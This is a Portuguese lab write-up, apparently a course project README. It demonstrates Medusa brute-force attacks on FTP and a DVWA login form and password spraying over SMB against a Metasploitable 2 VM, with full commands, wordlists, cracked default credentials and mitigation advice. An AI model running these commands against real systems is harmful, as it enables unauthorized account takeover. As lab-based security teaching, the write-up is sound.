\# Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux



Projeto prático desenvolvido para o desafio de Cibersegurança da \*\*DIO\*\*, com o objetivo de simular ataques de força bruta e \*password spraying\* em ambiente controlado utilizando \*\*Kali Linux\*\*, \*\*Metasploitable 2\*\*, \*\*DVWA\*\* e \*\*Medusa\*\*, além de documentar evidências e medidas de mitigação.



> \\\*\\\*Aviso:\\\*\\\* Todos os testes descritos neste repositório foram realizados exclusivamente em ambiente virtualizado e isolado (\\\*Host-Only\\\*), com fins estritamente educacionais e de estudo em segurança defensiva e ofensiva.



\\---



\## Objetivos do Laboratório



\* Configurar um ambiente de testes isolado entre máquina atacante (\*\*Kali Linux\*\*) e alvo vulnerável (\*\*Metasploitable 2\*\*).

\* Mapear serviços ativos utilizando \*\*Nmap\*\*.

\* Executar ataques de força bruta contra serviços \*\*FTP\*\* e formulários web (\*\*DVWA\*\*).

\* Realizar \*password spraying\* no serviço \*\*SMB\*\*, validando o acesso com \*\*smbclient\*\*.

\* Propor controles e boas práticas de defesa para mitigar esse tipo de ataque em ambientes corporativos.



\\---



\## Arquitetura do Ambiente



\* \*\*Hypervisor:\*\* Oracle VirtualBox

\* \*\*Rede:\*\* Modo \*Host-Only\* (rede interna isolada entre as VMs)

\* \*\*Máquina Atacante:\*\* Kali Linux

\* \*\*Máquina Alvo:\*\* Metasploitable 2 (`192.168.56.102`)



\### Reconhecimento de Serviços (Nmap)



Para identificar portas abertas e versões de serviços sem depender de resolução DNS externa na rede isolada, foi executado o comando:



```bash

nmap -n -sV 192.168.56.102

```



Principais serviços identificados relevantes para o desafio:



\* \*\*21/tcp (FTP):\*\* `vsftpd 2.3.4`

\* \*\*80/tcp (HTTP):\*\* `Apache httpd 2.2.8` (hospedando o DVWA)

\* \*\*139/tcp e 445/tcp (SMB):\*\* `Samba smbd 3.X - 4.X`



!\\\[Escaneamento com Nmap](images/escaneamento-com-nmap.jpg)



\\---



\## Estrutura do Repositório



```text

.

├── README.md

├── wordlists/

│   ├── users.txt

│   └── passwords.txt

└── images/

         ├── escaneamento-com-nmap.jpg

         ├── pastas-do-projeto-e-wordlists.jpg

         ├── medusa-ataque-ftp-resultado-1.jpg

         ├── medusa-ataque-ftp-resultado-2.jpg

         ├── medusa-ataque-ftp-resultado-3.jpg

         ├── medusa-ataque-ftp-resultado-4.jpg

         ├── dvwa-tela-de-login.jpg

         ├── dvwa-pagina-inicial.jpg

         ├── dvwa-nivel-de-seguranca-low.jpg

         ├── phpsessid.jpg

         ├── medusa-ataque-dvwa-resultado-1.jpg

         ├── medusa-ataque-dvwa-resultado-2.jpg

         ├── medusa-ataque-dvwa-resultado-3.jpg

         ├── medusa-ataque-smb-password-spraying-resultado.jpg

         ├── validacao-smbclient-resultado-1.jpg

         └── validacao-smbclient-resultado-2.jpg

```



\### Wordlists Utilizadas



Foram criadas duas \*wordlists\* simples na pasta `wordlists/` para validar os cenários de autenticação fraca:



\* \*\*`wordlists/users.txt`:\*\* `admin`, `msfadmin`, `user`, `ftp`, `service`, `postgres`

\* \*\*`wordlists/passwords.txt`:\*\* `123456`, `password`, `admin`, `msfadmin`, `service`, `postgres`, `toor`



!\\\[Pastas do Projeto e Wordlists](images/pastas-do-projeto-e-wordlists.jpg)



\\---



\## ⚔️ Execução dos Cenários de Ataque



\### 1\\. Força Bruta no Serviço FTP (Porta 21)



Comando executado no Kali Linux utilizando o módulo `ftp` do Medusa com 4 \*threads\* simultâneas:



```bash

medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4

```



\*\*Credenciais válidas descobertas (`\\\[SUCCESS]`):\*\*



\* `msfadmin:msfadmin`

\* `ftp:password` e `ftp:123456`

\* `service:service`

\* `postgres:postgres`



!\\\[Resultado FTP 1](images/medusa-ataque-ftp-resultado-1.jpg)

!\\\[Resultado FTP 2](images/medusa-ataque-ftp-resultado-2.jpg)

!\\\[Resultado FTP 3](images/medusa-ataque-ftp-resultado-3.jpg)

!\\\[Resultado FTP 4](images/medusa-ataque-ftp-resultado-4.jpg)



\\---



\### 2\\. Força Bruta em Formulário Web (DVWA)



\#### Preparação do Alvo



1\. Acesso à aplicação web em `http://192.168.56.102/dvwa/login.php` com as credenciais padrão (`admin` / `password`).

2\. Configuração do nível de segurança em \*\*DVWA Security\*\* para \*\*Low\*\*.

3\. Extração do cookie de sessão `PHPSESSID` via \*DevTools\* do navegador para autenticar as requisições do Medusa na rota `/dvwa/vulnerabilities/brute/`.



!\\\[DVWA Tela de Login](images/dvwa-tela-de-login.jpg)

!\\\[DVWA Página Inicial](images/dvwa-pagina-inicial.jpg)

!\\\[DVWA Nível Low](images/dvwa-nivel-de-seguranca-low.jpg)

!\\\[Captura do PHPSESSID](images/phpsessid.jpg)



\#### Execução com Medusa



```bash

medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M http -m DIR:/dvwa/vulnerabilities/brute/ -m METHOD:GET -m FORM:"username=^USER^\\\&password=^PASS^\\\&Login=Login" -m DENY-SIGNAL:"Username and/or password incorrect." -m COOKIE:"PHPSESSID=796288197834bb905a81e51ef839eb12; security=low" -t 4

```



O Medusa automatizou as requisições HTTP contra o formulário de login, validando o acesso com `admin:password` e demonstrando como a ausência de \*rate limiting\* ou bloqueio permite testar múltiplas combinações rapidamente.



!\\\[Resultado DVWA 1](images/medusa-ataque-dvwa-resultado-1.jpg)

!\\\[Resultado DVWA 2](images/medusa-ataque-dvwa-resultado-2.jpg)

!\\\[Resultado DVWA 3](images/medusa-ataque-dvwa-resultado-3.jpg)



\\---



\### 3\\. Password Spraying e Validação no SMB (Portas 139/445)



Para simular um ataque mais discreto que evita bloquear contas por excesso de tentativas em um único usuário, foi aplicada a técnica de \*\*Password Spraying\*\* (testando uma senha comum contra vários usuários com o parâmetro `-L`):



```bash

medusa -h 192.168.56.102 -U wordlists/users.txt -p msfadmin -M smbnt -L -t 4

```



\*\*Resultado encontrado:\*\*



\* `msfadmin:msfadmin` (`\\\[SUCCESS (ADMIN$ - Access Allowed)]`)



!\\\[Resultado SMB Password Spraying](images/medusa-ataque-smb-password-spraying-resultado.jpg)



\#### Validação de Acesso com `smbclient`



Com a credencial obtida, o acesso aos compartilhamentos foi validado utilizando o utilitário `smbclient`:



```bash

smbclient -L //192.168.56.102 -U msfadmin%msfadmin

smbclient //192.168.56.102/tmp -U msfadmin%msfadmin

```



!\\\[Validação smbclient 1](images/validacao-smbclient-resultado-1.jpg)

!\\\[Validação smbclient 2](images/validacao-smbclient-resultado-2.jpg)



\\---



\## Recomendações de Mitigação e Defesa



Para proteger ambientes reais contra ataques de força bruta e \*password spraying\*, recomendam-se as seguintes medidas:



1\. \*\*Política de Senhas Fortes e MFA:\*\* exigir senhas longas, complexas e únicas (proibindo senhas padrão de fábrica/sistema) e habilitar \*\*Autenticação Multifator (MFA)\*\* em serviços críticos e acessos remotos.

2\. \*\*Bloqueio de Conta e \*Rate Limiting\*:\*\* configurar bloqueio temporário após um limite de tentativas falhas (\*Account Lockout Policy\*), além de atrasos progressivos (\*throttling\*) e CAPTCHA em formulários web.

3\. \*\*Proteção Automatizada contra Intrusão:\*\* utilizar ferramentas como \*\*Fail2Ban\*\* ou regras de WAF/IPS para banir temporariamente IPs que gerem picos de falhas de autenticação.

4\. \*\*Endurecimento (\*Hardening\*) de Protocolos:\*\*



&#x20;  \* Substituir \*\*FTP\*\* (que trafega credenciais em texto claro) por \*\*SFTP\*\* ou \*\*FTPS\*\*.

&#x20;  \* Restringir enumeração anônima no \*\*SMB\*\*, desativar versões obsoletas (SMBv1) e aplicar o princípio do menor privilégio nos compartilhamentos.

5\. \*\*Monitoramento e Correlação de Logs (SIEM):\*\* centralizar logs de autenticação de servidores, aplicações web e controladores de domínio para alertar sobre múltiplas falhas seguidas de sucesso ou tentativas distribuídas (\*password spraying\*).